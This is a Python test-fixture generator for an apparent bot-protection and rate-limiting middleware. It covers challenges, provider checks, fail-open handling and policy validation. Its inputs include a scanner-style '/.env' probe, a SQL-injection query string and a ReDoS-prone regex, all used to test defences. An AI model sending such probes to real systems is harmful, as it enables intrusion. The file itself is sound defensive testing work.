        outcomes.add("record", of=of, status=200, outcome=outcome, keys={"card": card} if card else None)
    for headers in ([["X-Oluso-Outcome", " Declined "], ["Content-Type", "text/plain"]],
        [["x-oluso-outcome", "failure"]],
                    [["Content-Type", "text/plain"]]):
        outcomes.add("take_outcome", headers=headers)

    answers = scene("answers", "What a stopped request gets: a puzzle, a plain 429, or a 403", policy(
        challenge={"difficulty": 8, "pass_ttl": 600, "max_uses": 2},
        global_limits=[limit("soft", "ip", 1, passable=True)],
        actions={"hold": {"limits": [limit("held", "ip", 1, verdict="hold")]},
            "firm": {"limits": [limit("firm", "ip", 1)]}}),
        CHALLENGE_SECRET=SECRET, RETRY_AFTER=77)
    handle(answers)
    handle(answers, save="t1")
    handle(answers, headers={"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"})
    handle(answers, headers=[["User-Agent", "ExampleApp/1"], ["Accept", "text/html"]])
    path = "/.oluso/challenge"
    given = {"headers": JSON, "scheme": "https"}
    handle(answers, path, "POST", body='{"token": "{{t1}}", "answer": {"wrong": 8}}', save="t2", **given)
    handle(answers, path, "POST", body='{"token": "{{t1}}", "answer": {"solve": 8}}', save="p1", **given)
    for _ in range(3):
        handle(answers, headers={"Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})
    handle(answers, path, save="t3")
    handle(answers, "/.OLUSO//challenge/", prefix="/app")
    handle(answers, path, "PUT")
    handle(answers, path, "POST", headers=JSON, body="{}")
    handle(answers, path, "POST", headers=JSON, body="")
    for action in ("hold", "hold", "firm", "firm"):
        handle(answers, remote="203.0.113.5", action=action)
    handle(answers, "/.env", remote="203.0.113.6", query="id=1%27+OR+1=1--")

    secure = scene("provider_answers", "The endpoint with a provider: what a client gets, and what it sends back",
        policy(
        challenge={"provider": {"name": "turnstile", "site_key": SITE_KEYS["turnstile"], "hosts": [HOST]}},
        global_limits=[limit("soft", "ip", 1, passable=True)]), CHALLENGE_SECRET=SECRET,
        PROVIDER_SECRETS={"turnstile": PROVIDER_SECRET})
    handle(secure)
    handle(secure, save="t1")
    handle(secure, path, "POST", headers=JSON, body='{"token": "{{t1}}", "provider_token": "pt-1"}', save="p1", reply={
        "status": 200,
        "body": '{"success": true, "hostname": "app.example.com", "action": "oluso", "cdata": "{{t1.cdata}}"}'})
    handle(secure, headers={"Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})

    down = scene("fail_open", "A store that fails lets requests through, and rests Oluso once it keeps failing",
                 policy(global_limits=[limit("rate", "ip", 1)]))
    of = handle(down)
    handle(down, "/.env", store_down=True)
    down.add("record", of=of, status=404, store_down=True)
    handle(down, store_down=True)
    handle(down, store_down=True)
    for _ in range(6):  # resting, though the store is back
        handle(down, "/.env")
    down.wait(20)
    handle(down, store_down=True)
    down.wait(20)
    handle(down, store_down=True)
    handle(down, "/.env")
    return found


def swaps() -> List[Scene]:
    swap = Scene("swap", "A new policy or rule pack takes over, and the counters stay", policy(
        global_limits=[limit("rate", "ip", 2)]))
    swap.decide()
    swap.decide()
    swap.add("swap", policy=policy(version="test-2", global_limits=[limit("rate", "ip", 5)]))
    swap.decide()
    swap.add("swap", rulepack=pack(rule("test/all", {"field": "path", "op": "prefix", "value": "/"})))
    swap.decide()
    swap.add("swap", policy=policy(version="test-3", global_limits=[limit("rate", "ip", 1)]))
    swap.decide()
    return [swap]


def loading() -> List[dict]:
    """Policies and rule packs, and whether Python accepts them."""
    bad_limits = [limit("a|b", "ip", 1), limit("a", "nobody", 1), limit("a", "ip", 0), limit("a", "ip", 1, 0),
                  limit("a", "ip", 1, verdict="allow"), limit("a", "ip", 1, outcome="nothing"), limit("a", "ip", 1,
                      distinct="ip"),
                  limit("a", "ip", 1, distinct="junk"), limit("a", "ip_objects", 1, distinct="path"), limit("a", "ip",
                      1, typo=1),
                  limit("a", "ip", 1, surge_factor=2), limit("a", "all", 1, surge_factor=0.5, spare={"within": 60}),
                  limit("a", "all", 1, surge_factor=2, baseline_windows=1, spare={"within": 60}), limit("a", "ip", 1,
                      min_failure_ratio=0.5),
                  limit("a", "ip", 1, outcome="failure", min_failure_ratio=1.5), limit("a", "ip", 1, passable=True,
                      verdict="block"),
                  limit("a", "ip", 1, confirmed_by="nothing"), limit("a", "ip", 1, min_unconfirmed_ratio=0.5),
                  limit("a", "ip", 1, min_distinct=2), limit("a", "ip", 1, distinct="path", min_distinct=1),
                  limit("a", "ip", 1, spare={"min_trust": 3}), limit("a", "all", 1, spare={}), limit("a", "ip", 1,
                      flag_ttl=-1),
                  limit("a", "ip", 1, flag_ttl="1h"), limit("a", "ip", "5"), limit("a", "ip", 1, passable="yes")]
    good_limits = [limit("a", "ip", 1), limit("a", "all", 1, spare={"within": 60}), limit("a", "ip", 1,
        distinct="path", min_distinct=2)]
    provider = {"name": "turnstile", "site_key": "0x4", "hosts": [HOST]}
    policies = [policy(global_limits=[item]) for item in bad_limits + good_limits] + [
        {}, {"version": ""}, {"version": 1}, {"version": "a"}, policy(mode="on"), policy(typo=1),
        policy(trusted_networks=["junk"]),
        policy(trusted_networks=["192.0.2.7/24"]), policy(address_flag_verdict="allow"), policy(probe_flag_ttl=-1),
        policy(probe_limit=-1), policy(routes=[{"name": "a"}]), policy(routes=[{"path_prefix": "/"}]),
        policy(routes=[{"name": "a", "path_prefix": "x"}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "kind": "robot"}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "allow_networks": ["192.0.2.0/24"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "decoy": True, "kind": "machine"}]),
        policy(routes=[{"name": "a", "path_prefix": "/a", "action": "nothing"}]),
        policy(routes=[{"name": "a", "path_prefix": "/{b"}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "hosts": ["*"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "hosts": []}]),
        policy(actions={"a": {"challenge_at": 90, "block_at": 50}}), policy(actions={"a": {"min_trust": 9}}),
        policy(actions={"a": {"below_trust": "allow"}}), policy(actions={"a": {"weights": {"ua_tool": -1}}}),
        policy(actions={"a": {"weights": {"ua_tool": "5"}}}), policy(actions={"a": {"disabled": "ua_tool"}}),
        policy(actions={"a": {"key_values": {"card": ["a"]}}}), policy(outcomes={"a": "ban"}),
        policy(outcomes={"failure": "failure"}),
        policy(keys={"ip": {}}), policy(keys={"Card Number": {}}), policy(keys={"a": {"prefix_of": "b", "digits": 3}}),
        policy(keys={"a": {}, "b": {"prefix_of": "a", "digits": 3}}),
        policy(keys={"a": {"normalize": "digits"}, "b": {"prefix_of": "a"}}),
        policy(failure_statuses=[99]), policy(failure_statuses=[]), policy(network_prefixes={"ipv4": 33}),
        policy(network_prefixes={"ipv4": 24, "ipv6": 48}), policy(caught_elsewhere={"verdict": "allow"}),
        policy(caught_elsewhere={}),
        policy(known_paths=[{"paths": ["x"]}]), policy(known_paths=[]), policy(known_paths=[{"paths": ["/a/*/b"]}]),
        policy(known_paths=[{"paths": ["/*"]}]), policy(known_paths=[{"paths": ["/a/{b}", "/c/*"]}]),
        policy(known_paths=[{"paths": ["/"], "hosts": ["other.example.com"]}]),
        policy(actions={"a": {"limits": [limit("a", "all", 1, surge_factor=2)]}}),
        policy(global_limits=[limit("a", "session", 1)]), policy(keys={"card": {}},
            global_limits=[limit("a", "card", 1)]),
        policy(keys={"card": {}}, actions={"a": {"key_values": {"card": ["a"]}}}), policy(challenge={"difficulty": 7}),
        policy(challenge={"difficulty": 29}), policy(challenge={"max_uses": 0}),
        policy(challenge={"provider": provider}),
        policy(challenge={"provider": {**provider, "name": "nobody"}}),
        policy(challenge={"provider": {**provider, "hosts": []}}),
        policy(challenge={"provider": {**provider, "secret": "x"}}),
        policy(challenge={"provider": {**provider, "size": "huge"}}),
        policy(challenge={"provider": {**provider, "min_score": 0.5}}),
        policy(challenge={"provider": {**provider, "timeout": 11}}),
        policy(session_keys="sid"), policy(session_keys=["sid"])]
    path = {"field": "path", "op": "prefix", "value": "/a"}
    whens = [path, {}, {"all": []}, {"all": [path], "any": [path]}, {"not": [path]}, {"field": "nothing",
        "op": "exists"},
             {"field": "query:", "op": "exists"}, {"field": "path", "op": "is", "value": "/a"}, {"field": "path",
             "op": "equals", "value": "a"},
             {"field": "path", "op": "exists", "value": 1}, {"field": "path", "op": "gt", "value": 1},
             {"field": "asn", "op": "gt", "value": 1},
             {"field": "asn", "op": "equals", "value": "1"}, {"field": "ip", "op": "equals", "value": "192.0.2.0/24"},
             {"field": "ip", "op": "in_network", "value": ["junk"]}, {"field": "ip", "op": "in_network",
             "value": ["192.0.2.0/24"]},
             {"field": "query:a", "op": "in", "value": []}, {"field": "query:a", "op": "gt", "value": "5"},
             {"field": "query:a", "op": "gt", "value": True},
             {"field": "query:a", "op": "longer_than", "value": -1}, {"field": "query:a", "op": "equals", "value": " "},
             {"field": "query:a", "op": "matches", "value": "(a+)+$"}, {"field": "query:a", "op": "matches",
             "value": "(?=a)b"},
             {"field": "query:a", "op": "matches", "value": "("}, {"field": "query:a", "op": "matches",
             "value": "^[a-z]{1,20}$"},
             {"field": "query:a", "op": "matches", "value": ".*a.*b.*c"}, {"field": "query:a", "op": "matches",
             "value": r"(a)\1"},
             {"field": "query:a", "op": "equals", "value": "b", "ignore_case": "yes"}, {"field": "path",
             "op": "equals", "value": "/a", "ignore_case": True},
             {"not": {"not": {"not": {"not": {"not": {"not": {"not": {"not": {"not": path}}}}}}}}}]
    extends = {"name": "a", "version": "1", "extends": "oluso:community"}
    packs = [pack(rule("test/a", when, {"path": "/a"})) for when in whens] + [
        {}, {"name": "a"}, {"name": "a", "version": "1"}, {"name": "a", "version": "1", "typo": 1},
        pack(extends="oluso:nothing"),
        pack(extends="oluso:default"), pack(extends="other.json"), pack(rule("Bad Id", path)), pack(rule("a/b", path),
            rule("a/b", path)),
        pack(rule("a/b", path, weight=-1)), pack(rule("a/b", path, weight=101)), pack(rule("a/b", path, mode="off")),
        pack({k: v for k, v in rule("a/b", path).items() if k != "examples"}), pack(rule("a/b", path, version=0)),
        pack(rule("ua_tool", path)), pack(blocked_networks=[{"cidr": "junk"}]),
        pack(blocked_networks=[{"cidr": "192.0.2.0/24", "expires": "soon"}]),
        pack(blocked_networks=[{"cidr": "192.0.2.7/24"}]), pack(scanner_paths="x"),
        pack(min_browser_versions={"chrome": "5"}),
        pack(datacenter_asns={"AS1": "a"}), pack(verified_crawlers=[{"name": "a"}]),
        {**extends, "overrides": {"oluso/nothing": {"weight": 1}}}, {**extends,
        "overrides": {"oluso/debugger-session": {"weight": 500}}},
        {**extends, "overrides": {"oluso/debugger-session": {"weight": 5}}}]
    return [{"kind": kind, "data": data} for kind, items in (("policy", policies), ("rulepack",
        packs)) for data in items]


def groups() -> Dict[str, List[dict]]:
    made = {"signals": signals, "routes": routes, "rules": rules, "limits": limits, "flags": flags, "keys": keys,
            "swap": swaps, "challenges": challenges, "python-tokens": python_tokens, "providers": provider_scenes,
            "runtime": runtime}
    return {name: [scene.data() for scene in build()] for name, build in made.items()}
